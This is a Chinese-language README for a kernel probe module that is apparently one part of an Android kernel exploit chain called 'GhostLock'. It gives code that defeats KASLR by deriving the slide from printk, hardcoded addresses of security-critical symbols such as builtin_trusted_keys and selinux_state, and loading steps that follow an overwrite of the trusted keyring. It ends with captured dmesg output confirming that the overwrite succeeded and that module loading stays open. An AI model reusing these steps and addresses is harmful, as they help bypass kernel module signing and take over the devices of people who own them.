# C.05 只读探针模块（glprobe）

用途：在**不新增任何导入符号**的前提下，把 8 个内核**数据符号**的运行时值打到 dmesg。
C.05 的 `CONFIG_KALLSYMS_ALL=n`，`/proc/kallsyms` 只有函数符号；而写死 static 地址又受
KASLR slide 影响。本模块用导入符号的运行时地址反推 slide：

```c
slide = (unsigned long)&printk - 0xffffff800813fed4UL;   /* printk 的 static 地址 */
*(volatile unsigned long *)(target_static + slide)
```

好处：

- 只导入 `printk`（其设备 CRC 已有），**不需要**为更多符号提取 `__kcrctab`；
- 地址在运行时算出来，**不用在加载前改 .ko 字节**，签名（覆盖整个模块）保持有效。

## 读取目标（static，运行时 +slide）

| # | 符号 | 地址 | 所在段 |
|---|---|---|---|
| 0 | `builtin_trusted_keys` | `0xffffff800a2d76a0` | .bss |
| 1 | `selinux_state->ss`（state+0x4cb0） | `0xffffff800a3c7fe0` | .bss |
| 2 | `modules_disabled` | `0xffffff800a2d2648` | .bss |
| 3 | `init_cred` | `0xffffff8009f6a820` | .kernel2 |
| 4 | `init_task.real_cred`（+0x7d0） | `0xffffff8009f5d7d0` | .kernel2 |
| 5 | `sysctl_perf_event_paranoid` | `0xffffff8009f4f17c` | .kernel2 |
| 6 | `pid_max` | `0xffffff8009f6a600` | .kernel2 |
| 7 | `selinux_state` 基址 | `0xffffff800a3c3330` | .bss |

全部落在已映射且已知可读的 `.kernel/.kernel2/.bss`，读取 8 字节不会缺页。

## 构建 / 签名 / 使用

构建命令行与 [hello](../hello/README.md) 相同（同一 `KBUILD_EXTRA_SYMBOLS`）。
签名用同一把 key、同一套规则（detached PKCS#7、内嵌证书、**-noattr**、末尾
`~Module signature appended~\n`）。

加载方式：把它当作 PoC 的 `hello.ko`（推到 `/data/local/tmp/hello.ko`），
GhostLock `ld` profile 的轮 5 换掉 `builtin_trusted_keys` 后由 init 域 `init_module` 加载。
helper 随后把内核日志导出到 `/data/local/tmp/ml-kmsg.txt`，里面即可看到：

```
glprobe: printk=... slide=...
glprobe: [0] <btk_addr> = <keyring 指针>     ← 与 [ml] BTK <- keyring 的值一致 ⇒ BTK 写落地
glprobe: [1] <ss_addr>  = <2MB 对齐指针>
glprobe: [2] ... modules_disabled = 0
...
```

## 边界

- 只读；不写内核内存、不注册 hook、不改全局状态。
- 模块加载后常驻（`module_init` 返回 0）。一次 boot 只加载一次。

## 实测（2026-12-04 21:44，boot #7）

```
glprobe: printk=ffffff889053fed4 slide=0000000888400000
glprobe: [0] ffffff88926d76a0 = ffffffdb186f6d00   # builtin_trusted_keys == 轮5 keyring ✓
glprobe: [1] ffffff88927c7fe0 = ffffffdb51662000   # selinux_state->ss
glprobe: [2] ffffff88926d2648 = 0000000000000000   # modules_disabled = 0
glprobe: [3] fffffff..236a820 = 0000000000000004   # init_cred usage=4, uid=0
glprobe: [4] fffffff..235d7d0 = ffffff889236a820   # init_task.real_cred == &init_cred
glprobe: [5] fffffff..234f17c = 00000204ffffffff   # perf_event_paranoid = -1
glprobe: [6] fffffff..236a600 = 0000012d00008000   # pid_max = 32768
glprobe: [7] fffffff..27c3330 = 0000010101010000   # selinux_state 头 8 字节
```

完整记录见 [docs/c05-probe-module.md](../../../docs/c05-probe-module.md)。
